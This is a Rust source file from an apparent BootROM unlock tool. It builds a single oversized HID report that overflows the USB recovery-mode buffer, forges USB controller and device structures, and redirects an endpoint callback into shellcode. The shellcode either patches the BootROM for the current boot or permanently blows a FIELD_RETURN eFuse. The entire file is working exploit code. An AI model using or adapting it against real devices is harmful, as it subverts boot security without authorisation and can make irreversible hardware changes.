//! Build the single-HID-report exploit payload.

use crate::addresses::TargetAddresses;
use crate::error::Error;
use crate::layouts::{Dtd, EhciRegs, EhciState, EpCallback, UsbDevice};
use crate::memory::TargetMemory;
use crate::shellcode::{assemble_field_return, assemble_rom_patch};

/// The first payload byte is an invalid HID report ID. It prevents a real SDP
/// operation while the overflow is written.
const REPORT_INVALID: u8 = 0xff;

/// The HID buffer starts at `sdp_hid_request + 3`. A 2048-byte report triggers
/// a device bug that waits for a zero-length packet. Limit the payload to 2047.
const MAX_PAYLOAD_LEN: usize = 2047;

/// The forged register block starts 0x140 bytes before the old register block.
const EHCI_REGS_BASE_OFFSET: u32 = 0x140;

/// Unlock mode.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Mode {
    /// Patch the BootROM for the current boot only.
    RomPatch,
    /// Blow the `FIELD_RETURN` eFuse permanently.
    FieldReturn,
}

impl Mode {
    /// Select the mode from the command line `--permanent` flag.
    pub fn from_permanent(permanent: bool) -> Self {
        if permanent {
            Self::FieldReturn
        } else {
            Self::RomPatch
        }
    }
}

/// A generated exploit payload and its target base address.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Payload {
    memory: TargetMemory,
}

impl Payload {
    /// Return the payload bytes.
    pub fn bytes(&self) -> &[u8] {
        self.memory.bytes()
    }

    /// Return the target address of payload byte zero.
    pub fn base(&self) -> u32 {
        self.memory.base()
    }

    /// Return the payload length in bytes.
    pub fn len(&self) -> usize {
        self.memory.bytes().len()
    }

    /// Return true when the payload has no bytes.
    pub fn is_empty(&self) -> bool {
        self.memory.bytes().is_empty()
    }

    /// Format the payload as a hexadecimal dump.
    pub fn dump(&self) -> String {
        self.memory.dump()
    }
}

/// Build the exploit payload for the target address map.
pub fn build_payload(addresses: &TargetAddresses, mode: Mode) -> Result<Payload, Error> {
    let mut memory = TargetMemory::new(addresses.report_buf);
    memory.place_relative(0, &[REPORT_INVALID])?;

    // Allocate all structures before filling them. They contain pointers to
    // each other and to the shellcode.
    let forged_dev_addr = memory.allocate(UsbDevice::SIZE, 4)?;
    let forged_ehci_addr = memory.allocate(EhciState::SIZE, 4)?;
    let forged_regs_data = memory.allocate(EhciRegs::SIZE, 4)?;
    let forged_regs_addr = forged_regs_data
        .checked_sub(EHCI_REGS_BASE_OFFSET)
        .ok_or(Error::AddressOverflow)?;
    let forged_dtd0_addr = memory.allocate(Dtd::SIZE, 4)?;
    let shellcode_addr = memory.allocate(0, 4)?;

    let shellcode = match mode {
        Mode::RomPatch => assemble_rom_patch(addresses, shellcode_addr)?,
        Mode::FieldReturn => assemble_field_return(addresses, shellcode_addr)?,
    };
    memory.place_absolute(shellcode_addr, &shellcode)?;

    let mut ep_callbacks = [EpCallback::default(); 8];
    ep_callbacks[0] = EpCallback {
        callback_fn: shellcode_addr
            .checked_add(1)
            .ok_or(Error::AddressOverflow)?,
        callback_param: 0,
        is_busy: false,
    };
    let forged_dev = UsbDevice {
        controller_handle: forged_ehci_addr,
        controller_interface: 0,
        device_callback: 2,
        ep_callbacks,
        device_address: 0,
        controller_id: 2,
        state: 0,
        is_resetting: false,
    };
    memory.place_absolute(forged_dev_addr, &forged_dev.encode())?;

    let mut dtd_hard = [0u32; 8];
    dtd_hard[0] = forged_dtd0_addr;
    let mut dtd_tail = [0u32; 8];
    dtd_tail[0] = forged_dtd0_addr;
    let forged_ehci = EhciState {
        device_handle: forged_dev_addr,
        register_base: forged_regs_addr,
        qh: addresses.scratch_mem,
        dtd: 0,
        dtd_free: 0,
        dtd_hard,
        dtd_tail,
        dtd_count: 0,
        endpoint_count: 8,
        is_resetting: false,
        controller_id: 2,
        speed: 2,
        is_suspending: false,
    };
    memory.place_absolute(forged_ehci_addr, &forged_ehci.encode())?;

    let interrupts = 1u32 << 0;
    let forged_regs = EhciRegs {
        usbcmd: 0,
        usbsts: interrupts,
        usbintr: interrupts,
        portsc1: 0,
        endptsetupstat: 0,
        endptprime: 0,
        endptflush: 0,
        endptstat: 0,
        endptcomplete: 1u32 << 0,
    };
    memory.place_absolute(forged_regs_data, &forged_regs.encode())?;

    let forged_dtd = Dtd {
        next_dtd_pointer: 1,
        dtd_token: 0,
    };
    memory.place_absolute(forged_dtd0_addr, &forged_dtd.encode())?;

    // Overwrite two of the three reachable bytes. One byte is sufficient for
    // the pointer and keeps the HID transfer below the 0x800-byte device bug.
    let clobber = forged_dev_addr.to_le_bytes();
    memory.place_absolute(addresses.sdp_dev, &clobber[..2])?;

    let len = memory.bytes().len();
    if len > MAX_PAYLOAD_LEN {
        return Err(Error::PayloadTooLarge {
            len,
            max: MAX_PAYLOAD_LEN,
        });
    }

    Ok(Payload { memory })
}
